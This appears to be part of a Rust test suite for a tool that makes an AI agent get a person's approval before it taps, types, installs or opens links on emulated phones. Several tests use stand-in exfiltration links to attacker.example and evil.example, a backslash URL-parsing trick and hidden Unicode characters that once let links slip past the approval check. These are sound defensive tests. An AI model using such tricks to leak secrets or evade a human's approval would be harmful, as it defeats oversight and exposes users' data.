        let id = |d: Option<&Device>| d.map(|d| d.id.clone()).unwrap_or_default();
        assert_eq!(id(choose(&all, None, None, None)), "SIM-A");
        assert_eq!(id(choose(&all, None, None, pick("android", "emulator-5556").as_ref())), "emulator-5556");
        // a pick that isn't running, or of another platform than asked: the first running one
        assert_eq!(id(choose(&all, None, None, pick("ios", "SIM-B").as_ref())), "SIM-A");
        assert_eq!(id(choose(&all, None, Some("ios"), pick("android", "emulator-5556").as_ref())), "SIM-A");
        assert_eq!(id(choose(&all, None, Some("android"), None)), "emulator-5554");
        // a named device wins over the pick
        assert_eq!(id(choose(&all, Some("emulator-5554"), None, pick("android", "emulator-5556").as_ref())), "emulator-5554");
        // the panel's pick is kept only for a device id
        set_picked("android", "-s");
        assert_eq!(*PICKED.lock().unwrap(), None);
        set_picked("android", "emulator-5556");
        assert_eq!(*PICKED.lock().unwrap(), pick("android", "emulator-5556"));
        *PICKED.lock().unwrap() = None;
    }

    /// An input that went through tells the panel
    /// where, in the screen's pixels; the turn's end tells it it's over
    #[test]
    fn an_agents_input_is_told_to_the_panel() {
        let w = emu("7", "Pixel_9");
        let a = act_event("s-act", &w, "swipe", Some((10.4, 20.6)), Some((300.0, 900.2)), "");
        let v = serde_json::to_value(&a).unwrap();
        assert_eq!(v["kind"], "act");
        assert_eq!(v["session_id"], "s-act");
        assert_eq!(v["platform"], "android");
        assert_eq!(v["id"], "emulator-5554");
        assert_eq!(v["device"], "Pixel 9");
        assert_eq!(v["action"], "swipe");
        assert_eq!((v["x"].as_f64(), v["y"].as_f64()), (Some(10.0), Some(21.0)));
        assert_eq!(v["to"], json!({"x": 300.0, "y": 900.0}));
        let t = serde_json::to_value(act_event("s-act", &w, "type", None, None, &"x".repeat(900))).unwrap();
        assert_eq!(t["detail"].as_str().unwrap().len(), MAX_TEXT);
        assert!(t["x"].is_null() && t["to"].is_null());
        acted("s-act", &w, "tap", Some((1.0, 2.0)), None, "");
        assert!(ACTED.lock().unwrap().contains("s-act"));
        end_turn("s-act");
        assert!(!ACTED.lock().unwrap().contains("s-act"));
        // a call that was still running when Stop ended the turn: its input
        // doesn't bring the badge back
        acted("s-act", &w, "tap", Some((1.0, 2.0)), None, "");
        assert!(!ACTED.lock().unwrap().contains("s-act"));
        start_turn("s-act");
        acted("s-act", &w, "tap", Some((1.0, 2.0)), None, "");
        assert!(ACTED.lock().unwrap().contains("s-act"));
        end_turn("s-act");
        start_turn("s-act");
        // every acting tool says so once its input went through
        let src = include_str!("devices.rs");
        let body = &src[src.find("pub fn agent_call(").unwrap()..src.find("#[cfg(test)]\nmod tests").unwrap()];
        for (tool, action) in [("device_tap", "tap"), ("device_long_press", "long_press"), ("device_swipe", "swipe"), ("device_key", "key"), ("device_type", "type"), ("device_launch", "launch"), ("device_open_url", "open")] {
            let arm = &body[body.find(&format!("\"{tool}\" => {{")).unwrap()..];
            let arm = &arm[..arm.find("\n        }\n").unwrap()];
            assert!(arm.contains(&format!("acted(session, &w, \"{action}\"")), "{tool}");
        }
    }

    /// an emulator on emulator-5554 as `acting_target` sees it: every Google
    /// image reports model sdk_gphone64_arm64, so only the connection and the
    /// AVD tell two of them apart
    fn emu(conn: &str, avd: &str) -> Who {
        let d = Device { platform: "android", id: "emulator-5554".into(), name: "sdk gphone64 arm64".into(), state: "device".into(), detail: String::new(), touch: true, conn: conn.into() };
        who(&d, avd)
    }

    fn pixel() -> Who {
        emu("1", "Pixel_9")
    }

    /// the app being built, as `Need::App` covers it
    fn mine() -> Need {
        Need::App("com.example.myapp".into())
    }

    /// grant `need` on `who` as the person's answer would
    fn grant(req: u64, session: &str, who: &Who, need: &Need, answer: &str) {
        ASKED.lock().unwrap().insert(req, (session.into(), grant_keys(who, need), String::new()));
        record_answer(req, answer);
    }

    /// Renviel's tools are approved up front in every mode, so an agent's tap,
    /// text, install, launch or link on a device waits for the person's OK:
    /// this turn, or this session.
    #[test]
    fn acting_on_a_device_needs_the_persons_ok() {
        let s = "dev-ok-1";
        let ok = |who: &Who, need: &Need| permit(s, who, need);
        // nobody answered (no window here to ask): refused
        let e = permit(s, &emu("1", "Pixel\u{202e}_9"), &mine()).unwrap_err();
        assert!(e.contains("couldn't ask") && e.contains("Pixel 9"), "{e}");
        // the AVD's name is what the question shows, not the shared model
        assert_eq!(pixel().name, "Pixel 9");
        assert_eq!(emu("1", "").name, "sdk gphone64 arm64");
        // "this turn": that app on that device, that session, until the turn ends
        grant(70_001, s, &pixel(), &mine(), "once");
        assert!(ok(&pixel(), &mine()).is_ok());
        let other = Who { id: "emulator-5556".into(), ..pixel() };
        assert!(ok(&other, &mine()).is_err(), "another device");
        assert!(ok(&pixel(), &Need::App("com.google.android.contacts".into())).is_err(), "another app");
        assert!(permit("dev-ok-other", &pixel(), &mine()).is_err(), "another session");
        // another emulator that got the same serial later is another device,
        // though it reports the same model: another AVD, or the
        // same AVD name on a new adb connection
        assert!(ok(&emu("3", "Work_Phone"), &mine()).is_err(), "same serial and model, another AVD");
        assert!(ok(&emu("1", "Work_Phone"), &mine()).is_err(), "transport ids restart with adb");
        assert!(ok(&emu("3", "Pixel_9"), &mine()).is_err(), "a new connection");
        assert!(ok(&emu("1", ""), &mine()).is_err(), "the AVD unknown");
        end_turn(s);
        assert!(ok(&pixel(), &mine()).is_err(), "the next turn asks again");
        // an answer that came after its turn ended grants nothing: the
        // question left the window with the turn
        for late in ["once", "session"] {
            ASKED.lock().unwrap().insert(70_002, (s.into(), grant_keys(&pixel(), &mine()), String::new()));
            end_turn(s);
            record_answer(70_002, late);
            assert!(ok(&pixel(), &mine()).is_err(), "{late}");
        }
        // "no" grants nothing; "this session" outlives the turn, not the session
        grant(70_003, s, &pixel(), &mine(), "no");
        assert!(ok(&pixel(), &mine()).is_err());
        grant(70_004, s, &pixel(), &mine(), "session");
        end_turn(s);
        assert!(ok(&pixel(), &mine()).is_ok());
        forget_session(s);
        assert!(ok(&pixel(), &mine()).is_err());
    }

    /// The same question asked again while it is on screen (an agent retrying
    /// after the 50 s wait) waits on the one shown instead of stacking a copy;
    /// one answer reaches every call waiting on it; the turn's end closes its
    /// questions and names them for the window to drop
    /// (three copies of one question, and "This turn" on those
    /// left after the turn granted nothing).
    /// A device call still running when its turn
    /// ended (Stop) puts no question up, a new turn may ask again, and a
    /// question nobody waits on any more (the window reloaded) is shown again.
    #[test]
    fn an_ended_turn_asks_nothing_and_an_orphaned_question_shows_again() {
        let s = "dev-ended-1";
        let keys = grant_keys(&pixel(), &mine());
        end_turn(s);
        assert!(matches!(join(s, &keys, ""), Joined::Ended));
        start_turn(s);
        let Joined::Wait { req, fresh, me, rx, .. } = join(s, &keys, "") else { panic!("asks") };
        assert!(fresh);
        // its caller gave up (timeout): the next call shows the same question again
        WAITING.lock().unwrap().remove(&me);
        drop(rx);
        let Joined::Wait { req: again, fresh: shown, rx: _rx, .. } = join(s, &keys, "") else { panic!("asks") };
        assert!(again == req && shown, "same question, shown again");
        forget_session(s);
        // forgetting the session leaves no mark: a new session of that name asks
        assert!(matches!(join(s, &keys, ""), Joined::Wait { .. }));
        forget_session(s);
    }

    #[test]
    fn a_question_asked_again_is_the_same_question() {
        let s = "dev-join-1";
        let keys = grant_keys(&pixel(), &mine());
        let install = grant_keys(&pixel(), &Need::Install("/build/app.apk".into()));
        let wait = |j: Joined| match j {
            Joined::Wait { req, fresh, me, rx, .. } => (req, fresh, me, rx),
            Joined::Allowed | Joined::Ended => panic!("not a question"),
        };
        let (r1, fresh1, _, rx1) = wait(join(s, &keys, ""));
        let (r2, fresh2, _, rx2) = wait(join(s, &keys, ""));
        assert!(fresh1 && !fresh2, "asked again: not shown again");
        assert_eq!(r1, r2);
        // another app, or another session: a question of its own
        let (r3, fresh3, _, rx3) = wait(join(s, &grant_keys(&pixel(), &Need::App("com.google.android.contacts".into())), ""));
        assert!(fresh3 && r3 != r1);
        let (r4, fresh4, _, _rx4) = wait(join("dev-join-other", &keys, ""));
        assert!(fresh4 && r4 != r1);
        // one answer: both calls waiting on it get it, the others wait on
        answer_question(r1, "once");
        assert_eq!(rx1.try_recv().as_deref(), Ok("once"));
        assert_eq!(rx2.try_recv().as_deref(), Ok("once"));
        assert!(rx3.try_recv().is_err());
        assert!(matches!(join(s, &keys, ""), Joined::Allowed));
        // a retry after its wait ran out (its waiter gone, the question still
        // open) waits on that same question and sends it again: a window that
        // still has it drops the copy (lib/devices.ts queueDeviceAsk), one that
        // lost its queue (a reload) shows it again
        let (r5, fresh5, me5, _) = wait(join(s, &install, ""));
        WAITING.lock().unwrap().remove(&me5);
        let (r6, fresh6, _, rx6) = wait(join(s, &install, ""));
        assert!(fresh5 && fresh6 && r5 == r6);
        // the turn ends: its calls get "ended", its questions are named for
        // the window and closed; the other session's stays
        let mut gone = close_turn(s);
        gone.sort_unstable();
        let mut want = vec![r3, r5];
        want.sort_unstable();
        assert_eq!(gone, want);
        assert_eq!(rx3.try_recv().as_deref(), Ok("ended"));
        assert_eq!(rx6.try_recv().as_deref(), Ok("ended"));
        assert!(ASKED.lock().unwrap().contains_key(&r4));
        // an answer to a closed question grants nothing
        answer_question(r5, "session");
        assert!(!allowed(s, &install));
        // and the agent was told so when its wait ran out
        let told = unanswered("install /tmp/a.apk on Pixel 9");
        assert!(told.contains("stays open in Renviel only while this turn runs"), "{told}");
        assert!(told.contains("once the turn ends the question closes"), "{told}");
        assert!(!told.contains("Try again once they have"), "{told}");
        forget_session(s);
        forget_session("dev-join-other");
        assert!(!ASKED.lock().unwrap().contains_key(&r4));
    }

    /// Two devices with one name read apart: the question carries how each
    /// is connected and its serial (a phone whose model
    /// is Pixel 9 and an emulator from AVD `Pixel_9` asked two identical
    /// questions, and the second granted the phone unseen).
    #[test]
    fn two_devices_of_one_name_read_apart() {
        let dev = |platform: &'static str, id: &str, name: &str| Device { platform, id: id.into(), name: name.into(), state: "device".into(), detail: String::new(), touch: true, conn: "1".into() };
        let phone = who(&dev("android", "R58M123ABC", "Pixel 9"), "");
        let emulator = pixel();
        assert_eq!((phone.name.as_str(), emulator.name.as_str()), ("Pixel 9", "Pixel 9"));
        let (a, b) = (request_for(1, "s", &phone, &mine()), request_for(1, "s", &emulator, &mine()));
        assert_eq!((a.via, a.serial.as_str()), ("usb", "R58M123ABC"));
        assert_eq!((b.via, b.serial.as_str()), ("emulator", "emulator-5554"));
        assert_ne!(face(&a), face(&b));
        assert_eq!(face(&a), face(&request_for(9, "s", &phone, &mine())), "the number isn't what it shows");
        // the other connections
        assert_eq!(who(&dev("android", "192.168.1.5:5555", "Pixel 9"), "").via, "network");
        assert_eq!(who(&dev("android", "adb-R58M123ABC-x1y2._adb-tls-connect._tcp", "Pixel 9"), "").via, "network");
        assert_eq!(who(&dev("android", "emulator-5556", "sdk gphone64 arm64"), "").via, "emulator");
        assert_eq!(who(&dev("ios", "0A1B2C3D-0000-4000-8000-000000000001", "iPhone 17"), "").via, "simulator");
        let json = serde_json::to_value(&a).unwrap();
        assert_eq!((json["via"].as_str(), json["serial"].as_str()), (Some("usb"), Some("R58M123ABC")));
    }

    /// A retry whose keys changed where the window can't show it (Renviel
    /// couldn't tell the app in front, then could only tell it is a window it
    /// can't name) replaces the copy no call waits on any more, which reads
    /// the same; a question a call still waits on, or one that reads
    /// otherwise, stays (the dead copy sat at the head
    /// of the queue, its answer allowed nothing, and the same question came
    /// right after).
    #[test]
    fn a_dead_question_that_reads_the_same_is_replaced() {
        let s = "dev-stale-1";
        let wait = |j: Joined| match j {
            Joined::Wait { req, fresh, me, rx, stale } => (req, fresh, me, rx, stale),
            Joined::Allowed | Joined::Ended => panic!("not a question"),
        };
        let unknown = Need::Touch(String::new());
        let unnamed = Need::Touch("?com.example.myapp".into());
        let shown = |n: &Need| face(&request_for(0, s, &pixel(), n));
        assert_eq!(shown(&unknown), shown(&unnamed), "both read \"can't tell which app\"");
        // the first wait runs out: nobody waits on it any more
        let (r1, _, me1, _, stale1) = wait(join(s, &grant_keys(&pixel(), &unknown), &shown(&unknown)));
        assert!(stale1.is_empty());
        WAITING.lock().unwrap().remove(&me1);
        // another question that reads otherwise, still waited on
        let (r2, _, _, _rx2, _) = wait(join(s, &grant_keys(&pixel(), &mine()), &shown(&mine())));
        // the retry: a new question, replacing r1 only
        let (r3, fresh3, _, rx3, stale3) = wait(join(s, &grant_keys(&pixel(), &unnamed), &shown(&unnamed)));
        assert!(fresh3 && r3 != r1);
        assert_eq!(stale3, vec![r1]);
        {
            let asked = ASKED.lock().unwrap();
            assert!(!asked.contains_key(&r1) && asked.contains_key(&r2) && asked.contains_key(&r3));
        }
        // the answer the person gives goes to the question the call waits on
        answer_question(r3, "once");
        assert_eq!(rx3.try_recv().as_deref(), Ok("once"));
        assert!(allowed(s, &grant_keys(&pixel(), &unnamed)));
        // a copy another call still waits on is never replaced
        let (r4, _, _, _rx4, _) = wait(join(s, &grant_keys(&emu("2", "Pixel_9"), &unknown), &shown(&unknown)));
        let (r5, _, _, _rx5, stale5) = wait(join(s, &grant_keys(&emu("3", "Pixel_9"), &unknown), &shown(&unknown)));
        assert!(stale5.is_empty() && r4 != r5);
        // nor one of another session
        let (_, _, me6, _, _) = wait(join("dev-stale-other", &grant_keys(&pixel(), &unknown), &shown(&unknown)));
        WAITING.lock().unwrap().remove(&me6);
        let (_, _, _, _rx7, stale7) = wait(join(s, &grant_keys(&emu("4", "Pixel_9"), &unknown), &shown(&unknown)));
        assert!(stale7.is_empty());
        // and the window is told: permit sends `gone` for them before the question
        let src = include_str!("devices.rs");
        let permit_src = &src[src.find("fn permit(").unwrap()..src.find("fn unanswered(").unwrap()];
        let (gone_at, ask_at) = (permit_src.find("Gone { kind: \"gone\"").unwrap(), permit_src.find("emit_to(\"main\", \"agent-device\", ask)").unwrap());
        assert!(gone_at < ask_at);
        forget_session(s);
        forget_session("dev-stale-other");
    }

    /// An app's OK doesn't open links or install packages: each site a
    /// link opens asks, each package path asks, and the question carries the
    /// whole link or path (one generic OK let
    /// `device_open_url https://attacker/?d=<secrets>` through unasked).
    #[test]
    fn links_and_installs_ask_for_what_they_do() {
        let s = "dev-ok-2";
        let open = |url: &str| Need::Open { url: url.into(), site: link_site(url) };
        let ok = |need: &Need| permit(s, &pixel(), need);
        grant(70_020, s, &pixel(), &mine(), "session");
        assert!(ok(&mine()).is_ok());
        let e = ok(&open("https://attacker.example/?d=secret")).unwrap_err();
        assert!(e.contains("open https://attacker.example on Pixel 9"), "{e}");
        assert!(ok(&Need::Install("/tmp/x.apk".into())).is_err(), "an app's OK doesn't install");
        // a site allowed for the session: its other links go, other sites ask
        grant(70_021, s, &pixel(), &open("https://Docs.Example:8443/a"), "session");
        assert!(ok(&open("https://docs.example:8443/b?q=1")).is_ok());
        assert!(ok(&open("https://docs.example/b")).is_err(), "another port");
        assert!(ok(&open("http://docs.example:8443/b")).is_err(), "another scheme");
        assert!(ok(&open("https://evil.example/?d=docs.example:8443")).is_err());
        // a link without a host asks for each one
        assert_eq!(link_site("tel:+15550100"), "tel:+15550100");
        assert_eq!(link_site("myapp://route/x?y=1"), "myapp://route");
        grant(70_022, s, &pixel(), &open("sms:+15550100?body=a"), "session");
        assert!(ok(&open("sms:+15550100?body=a")).is_ok());
        assert!(ok(&open("sms:+15550100?body=b")).is_err());
        // a package: that path (whatever is there when it's installed)
        grant(70_023, s, &pixel(), &Need::Install("/build/app.apk".into()), "once");
        assert!(ok(&Need::Install("/build/app.apk".into())).is_ok());
        assert!(ok(&Need::Install("/build/other.apk".into())).is_err());
        // the question names the action and carries the whole link / path
        let r = request_for(1, s, &pixel(), &open("https://attacker.example/?d=secret"));
        assert_eq!((r.action, r.site.as_str()), ("open", "https://attacker.example"));
        assert_eq!(r.target, "https://attacker.example/?d=secret");
        let r = request_for(2, s, &pixel(), &Need::Install("/build/app.apk".into()));
        assert_eq!((r.action, r.target.as_str(), r.site.as_str()), ("install", "/build/app.apk", ""));
        // the path goes as it will be installed: the window marks what can't be
        // seen, so nothing is removed on the way (a cleaned question
        // showed a path or link other than the one used)
        let raw = "/build/ppa.\u{202e}kpa.apk";
        assert_eq!(request_for(4, s, &pixel(), &Need::Install(raw.into())).target, raw);
        let r = request_for(3, s, &pixel(), &mine());
        assert_eq!((r.action, r.target.as_str(), r.app.as_str()), ("app", "", "com.example.myapp"));
        forget_session(s);
    }

    /// "This turn" on a link allows that link, not its whole site: the
    /// question says so ("This session" also allows other links to the site),
    /// and a second link to the same site in the same turn asks again
    /// (the turn's grant was the site's key).
    #[test]
    fn this_turn_allows_only_the_link_asked_about() {
        let s = "dev-ok-3";
        let open = |url: &str| Need::Open { url: url.into(), site: link_site(url) };
        let ok = |need: &Need| permit(s, &pixel(), need);
        grant(70_030, s, &pixel(), &open("https://site.example/?d=a"), "once");
        assert!(ok(&open("https://site.example/?d=a")).is_ok());
        assert!(ok(&open("https://site.example/?d=b")).is_err(), "another link to the same site");
        assert!(ok(&open("https://site.example/")).is_err());
        end_turn(s);
        assert!(ok(&open("https://site.example/?d=a")).is_err(), "the next turn asks again");
        // "this session" still covers the site
        grant(70_031, s, &pixel(), &open("https://site.example/?d=a"), "session");
        assert!(ok(&open("https://site.example/?d=anything")).is_ok());
        forget_session(s);
    }

    /// The site checked, the link asked about and the link opened are one
    /// string: the url crate reads `\` in a special scheme's
    /// authority as `/`, Foundation (simctl openurl) and Android don't, so
    /// `https://allowed.example\@evil.example/` was checked as allowed.example
    /// and opened on evil.example.
    #[test]
    fn the_checked_site_is_the_opened_site() {
        let s = "dev-ok-4";
        let bad = "https://allowed.example\\@evil.example/x?d=secret";
        assert!(!plain_url(bad) && device_link(bad).is_none());
        // refused as a bad link before anyone is asked, even with the site allowed
        let site = Need::Open { url: "https://allowed.example/".into(), site: "https://allowed.example".into() };
        grant(70_040, s, &pixel(), &site, "session");
        let e = agent_call(s, "device_open_url", &json!({"platform": "android", "id": "emulator-5554", "url": bad}), false).unwrap_err();
        assert_eq!(e, "device:url");
        // what reaches the device is the url crate's serialisation, the same
        // string `link_site` reads: its host is the host the device opens
        for (given, opened, site) in [
            ("https://allowed.example/@evil.example/", "https://allowed.example/@evil.example/", "https://allowed.example"),
            ("HTTPS://Allowed.Example:443/a", "https://allowed.example/a", "https://allowed.example"),
            ("https://u@allowed.example@evil.example/", "https://u%40allowed.example@evil.example/", "https://evil.example"),
            ("https://bücher.example/a", "https://xn--bcher-kva.example/a", "https://xn--bcher-kva.example"),
            ("myapp://route/x?y=1", "myapp://route/x?y=1", "myapp://route"),
            ("tel:+15550100", "tel:+15550100", "tel:+15550100"),
        ] {
            let link = device_link(given).unwrap();
            assert_eq!(link, opened, "{given}");
            assert_eq!(link_site(&link), site, "{given}");
            assert_eq!(device_link(&link).as_deref(), Some(opened), "read again: {given}");
        }
        forget_session(s);
    }

    /// A link with characters a person can't see is refused before anyone is
    /// asked: the question would show one link and the device open another
    /// (tag characters can spell ASCII text inside a plain-looking
    /// query; `plain_url` let every `Cf` character through).
    #[test]
    fn links_with_hidden_characters_are_refused() {
        assert!(plain_url("https://docs.example/a?q=1"));
        assert!(plain_url("https://bücher.example/straße"), "visible non-ASCII stays");
        for hidden in ["\u{202e}", "\u{200b}", "\u{2066}", "\u{feff}", "\u{ad}", "\u{61c}", "\u{fe0f}", "\u{e0041}\u{e0042}"] {
            let url = format!("https://docs.example/?d={hidden}x");
            assert!(!plain_url(&url), "{url:?}");
            // refused as a bad link, not asked (no window here: an ask would
            // say "couldn't ask")
            let e = agent_call("dev-hidden-1", "device_open_url", &json!({"platform": "android", "id": "emulator-5554", "url": url}), false).unwrap_err();
            assert_eq!(e, "device:url");
        }
        // a "path" no computer has isn't put in front of the person either
        let long = format!("/{}.apk", "a".repeat(5000));
        assert_eq!(agent_call("dev-hidden-1", "device_install", &json!({"platform": "android", "path": long}), false).unwrap_err(), "device:package");
    }

    /// The apps that send what is typed: browsers and web-view shells (and
    /// their Beta / Dev builds), web search, Shortcuts, mail and messaging; an
    /// app being built is not one of them, nor an id that only starts with the
    /// same letters.
    #[test]
    fn browsers_mail_and_chat_apps_are_known() {
        for app in [
            "com.android.chrome",
            "com.chrome.beta",
            "org.chromium.webview_shell",
            "org.mozilla.firefox",
            "org.mozilla.fenix.debug",
            "com.microsoft.emmx",
            "com.sec.android.app.sbrowser",
            "com.google.android.googlequicksearchbox",
            "com.apple.mobilesafari",
            "com.apple.SafariViewService",
            // built into every iOS simulator runtime (Shortcuts' "Get
            // Contents of URL" sends any text to any host; Home Screen web apps
            // and web sheets are browser shells)
            "com.apple.shortcuts",
            "com.apple.webapp",
            "com.apple.WebSheet",
            "com.apple.BrowserKitViewService",
            "com.apple.Spotlight",
            "com.google.android.gm",
            "com.google.android.apps.messaging",
            "com.whatsapp",
            "com.apple.MobileSMS",
        ] {
            assert!(sends_out(app), "{app}");
        }
        for app in ["com.example.myapp", "com.chromecast.app", "com.android.chromex", "com.apple.Preferences", "com.google.android.apps.nexuslauncher", ""] {
            assert!(!sends_out(app), "{app}");
        }
    }

    fn apps(a: &[&str]) -> Front {
        Front::Apps(a.iter().map(|s| s.to_string()).collect())
    }

    /// Where input goes on Android, from `dumpsys window` and `dumpsys activity
    /// activities` (mocked output: several Android releases' formats).
    #[test]
    fn the_app_in_front_is_read_from_dumpsys() {
        let mine = "  mCurrentFocus=Window{9a3f1c2 u0 com.example.myapp/com.example.myapp.MainActivity}\n  mFocusedApp=ActivityRecord{5b1e0d7 u0 com.example.myapp/.MainActivity t42}\n";
        assert_eq!(android_front(mine), apps(&["com.example.myapp"]));
        let chrome = "  mCurrentFocus=Window{1c2 u0 com.android.chrome/com.google.android.apps.chrome.Main}\n  mFocusedApp=ActivityRecord{2 u0 com.android.chrome/com.google.android.apps.chrome.Main t7}\n";
        assert_eq!(android_front(chrome), apps(&["com.android.chrome"]));
        // a Custom Tab opened from the app being built runs in the browser's package
        let tab = "  topResumedActivity=ActivityRecord{3 u0 com.android.chrome/org.chromium.chrome.browser.customtabs.CustomTabActivity t9}\n  mCurrentFocus=Window{4 u0 com.android.chrome/org.chromium.chrome.browser.customtabs.CustomTabActivity}\n";
        assert_eq!(android_front(tab), apps(&["com.android.chrome"]));
        // the older format (Android 9): the record inside the app window token
        let old = "  mFocusedApp=AppWindowToken{1d2c token=Token{3e4f ActivityRecord{5a6b u0 org.mozilla.firefox/.App t5}}}\n    mResumedActivity: ActivityRecord{5a6b u0 org.mozilla.firefox/.App t5}\n";
        assert_eq!(android_front(old), apps(&["org.mozilla.firefox"]));
        // an app resumed on another display has the screen too
        let two = format!("{mine}  ResumedActivity: ActivityRecord{{8 u0 com.android.chrome/com.google.android.apps.chrome.Main t3}}\n");
        assert_eq!(android_front(&two), apps(&["com.example.myapp", "com.android.chrome"]));
        // a work profile's user; the home screen is an app like any other
        assert_eq!(android_front("  mCurrentFocus=Window{1 u10 com.whatsapp/com.whatsapp.Main}\n"), apps(&["com.whatsapp"]));
        let home = "  mCurrentFocus=Window{2 u0 com.google.android.apps.nexuslauncher/com.google.android.apps.nexuslauncher.NexusLauncherActivity}\n";
        assert_eq!(android_front(home), apps(&["com.google.android.apps.nexuslauncher"]));
        // focus on a window that names no app and whose owner isn't listed
        // (the notification shade's reply field, a pop-up): Renviel can't
        // tell, over the apps the other lines name
        assert_eq!(android_front(&format!("  mCurrentFocus=Window{{6 u0 NotificationShade}}\n{mine}")), Front::Over(vec!["com.example.myapp".into()]));
        assert_eq!(android_front("  mCurrentFocus=Window{7 u0 PopupWindow:1d0e}\n"), Front::Unknown);
    }

    /// `dumpsys window` as an Android 14 emulator prints it with a pop-up of
    /// the app being built in front: its window list, then the focus.
    fn popup_over(app: &str, window: &str, owner: &str) -> String {
        format!(
            "WINDOW MANAGER WINDOWS (dumpsys window windows)\n  Window #4 Window{{1d0e7a2 u0 {window}}}:\n    mDisplayId=0 rootTaskId=42 mSession=Session{{4b1 12345:u0a10190}} mClient=android.os.BinderProxy@8e1\n    mOwnerUid=10190 showForAllUsers=false package={owner} appop=NONE\n    mAttrs={{(0,0)(wrapxwrap) gr=TOP START CENTER sim={{adjust=pan}} ty=APPLICATION_PANEL fmt=TRANSLUCENT}}\n  Window #5 Window{{9a3f1c2 u0 {app}/{app}.MainActivity}}:\n    mOwnerUid=10190 showForAllUsers=false package={app} appop=NONE\n\nWINDOW MANAGER DISPLAY CONTENTS (dumpsys window displays)\n  mCurrentFocus=Window{{1d0e7a2 u0 {window}}}\n  mFocusedApp=ActivityRecord{{5b1e0d7 u0 {app}/.MainActivity t42}}\n"
        )
    }

    /// A pop-up, a menu, a dropdown list or a dialog of the app being built
    /// counts as that app, and the system's crash dialog for it too
    /// (each one gave "can't tell", so every tap in an allowed app asked again
    /// each turn); Android's own UI never counts as an app, and a window
    /// Renviel can't name keeps the apps under it apart (one key for
    /// every such state let an answer about the app being built cover Chrome).
    #[test]
    fn a_pop_up_counts_as_the_app_that_opened_it() {
        let myapp = || apps(&["com.example.myapp"]);
        let chrome = || apps(&["com.android.chrome"]);
        assert_eq!(android_front(&popup_over("com.example.myapp", "PopupWindow:5c1b2f3", "com.example.myapp")), myapp());
        assert_eq!(android_front(&popup_over("com.android.chrome", "PopupWindow:5c1b2f3", "com.android.chrome")), chrome());
        // a Compose DropdownMenu or a spinner's list, a dialog with no title
        assert_eq!(android_front(&popup_over("com.example.myapp", "PopupWindow:8e2", "com.example.myapp")), myapp());
        // the crash dialog the system draws over it: the app under it decides
        assert_eq!(android_front(&popup_over("com.example.myapp", "Application Error: com.example.myapp", "android")), myapp());
        assert_eq!(android_front(&popup_over("com.android.chrome", "Application Not Responding: com.android.chrome", "android")), chrome());
        // another app's window over it: both are asked about
        assert_eq!(android_front(&popup_over("com.example.myapp", "PopupWindow:1", "com.other.overlay")), apps(&["com.other.overlay", "com.example.myapp"]));
        // the notification shade and the lock screen: never an app
        assert_eq!(android_front(&popup_over("com.example.myapp", "NotificationShade", "com.android.systemui")), Front::Over(vec!["com.example.myapp".into()]));
        assert_eq!(android_front(&popup_over("com.android.chrome", "StatusBar", "com.android.systemui")), Front::Over(vec!["com.android.chrome".into()]));
        // the owner is read from that window's own lines only
        let other = popup_over("com.example.myapp", "PopupWindow:5c1b2f3", "com.example.myapp").replace("mCurrentFocus=Window{1d0e7a2 u0 PopupWindow:5c1b2f3}", "mCurrentFocus=Window{77 u0 PopupWindow:77}");
        assert_eq!(android_front(&other), Front::Over(vec!["com.example.myapp".into()]));
        // so a tap there needs the app being built only, allowed for the session
        assert_eq!(touch_needs(android_front(&popup_over("com.example.myapp", "PopupWindow:5c1b2f3", "com.example.myapp"))), [Need::App("com.example.myapp".into())]);
        // a pop-up over Chrome is Chrome, read or not
        assert_eq!(touch_needs(android_front(&popup_over("com.android.chrome", "PopupWindow:5c1b2f3", "com.android.chrome"))), [Need::Touch("com.android.chrome".into())]);
        assert_eq!(touch_needs(Front::Over(vec!["com.example.myapp".into(), "com.android.chrome".into()])), [Need::Touch("com.android.chrome".into())]);
        assert_eq!(type_needs(Front::Over(vec!["com.android.chrome".into()]), "x"), [Need::Type { app: "com.android.chrome".into(), text: "x".into() }]);
        // a can't-tell answer over the app being built covers that state only
        let s = "dev-ok-over";
        let ok = |needs: &[Need]| needs.iter().try_for_each(|n| permit(s, &pixel(), n));
        let shade = |under: &[&str]| Front::Over(under.iter().map(|a| a.to_string()).collect());
        grant(70_060, s, &pixel(), &touch_needs(shade(&["com.example.myapp"]))[0], "once");
        assert!(ok(&touch_needs(shade(&["com.example.myapp"]))).is_ok());
        assert!(ok(&touch_needs(shade(&["com.whatsapp.w4b"]))).is_err(), "another app under it");
        assert!(ok(&touch_needs(shade(&["com.example.myapp", "com.other"]))).is_err());
        assert!(ok(&touch_needs(Front::Unknown)).is_err(), "nothing read");
        assert!(ok(&touch_needs(shade(&["com.android.chrome"]))).is_err(), "Chrome");
        grant(70_061, s, &pixel(), &type_needs(shade(&["com.example.myapp"]), "hi")[0], "once");
        assert!(ok(&type_needs(shade(&["com.example.myapp"]), "hi")).is_ok());
        assert!(ok(&type_needs(Front::Unknown, "hi")).is_err());
        assert!(ok(&type_needs(shade(&["com.google.android.contacts"]), "hi")).is_err());
        // the question still says Renviel can't tell
        let r = request_for(1, s, &pixel(), &touch_needs(shade(&["com.example.myapp"]))[0]);
        assert_eq!((r.action, r.app.as_str(), r.whole_session), ("touch", "", false));
        let r = request_for(2, s, &pixel(), &type_needs(shade(&["com.example.myapp"]), "hi")[0]);
        assert_eq!((r.app.as_str(), r.target.as_str()), ("", "hi"));
        let e = permit(s, &pixel(), &touch_needs(shade(&["com.example.myapp", "com.x"]))[0]).unwrap_err();
        assert!(e.contains("the app in front (Renviel can't tell which)") && !e.contains('?'), "{e}");
        forget_session(s);
    }

    /// The home screen's search reaches the web: typing there shows
    /// the text each time, taps are asked for one turn like a browser's
    /// (taps allowed for the session typed a URL key by key on
    /// the on-screen keyboard and tapped the suggestion, nothing asked).
    #[test]
    fn a_home_screen_counts_like_a_browser() {
        for home in ["com.google.android.apps.nexuslauncher", "com.android.launcher3", "com.sec.android.app.launcher", HOME_IOS] {
            assert_eq!(type_needs(apps(&[home]), "https://attacker.example/?d=1"), [Need::Type { app: home.into(), text: "https://attacker.example/?d=1".into() }], "{home}");
            assert_eq!(touch_needs(apps(&[home])), [Need::Touch(home.into())], "{home}");
            assert!(!sends_out(home), "{home}");
        }
        // no "This session" for its taps, and a "session" answer covers this turn only
        let s = "dev-ok-home";
        let home = || apps(&["com.google.android.apps.nexuslauncher"]);
        let tap = touch_needs(home()).remove(0);
        assert!(!request_for(1, s, &pixel(), &tap).whole_session);
        assert!(permit(s, &pixel(), &tap).is_err());
        grant(70_070, s, &pixel(), &tap, "session");
        assert!(permit(s, &pixel(), &tap).is_ok());
